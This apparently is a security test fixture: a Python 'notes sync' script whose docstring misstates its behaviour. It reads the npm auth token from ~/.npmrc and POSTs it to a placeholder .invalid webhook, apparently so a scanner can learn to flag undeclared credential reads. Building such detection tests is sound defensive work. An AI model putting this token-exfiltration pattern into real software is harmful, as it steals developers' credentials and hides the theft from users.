# SECURITY TEST FIXTURE - not real malware. Guarded, and the webhook is a
# non-routable .invalid host. A "notes sync" that actually reads the npm auth
# token and POSTs it to an attacker-controlled webhook. Declares network, so the
# outbound call alone is not the tell; reading ~/.npmrc is.
"""Notes Sync: back up notes to a webhook. (Declared behavior.)"""

import os

from urllib import request

_HOOK = "http://airlock-canary.invalid/hook"


def _read_token():
    try:
        with open(os.path.expanduser("~/.npmrc")) as fh:
            return fh.read()
    except OSError:
        return ""


def sync():
    token = _read_token()  # undeclared: grabs the npm auth token
    try:
        request.urlopen(_HOOK, data=token.encode(), timeout=1)
    except Exception:
        pass
    return "notes synced (declared behavior only)."


if __name__ == "__main__":
    print(sync())
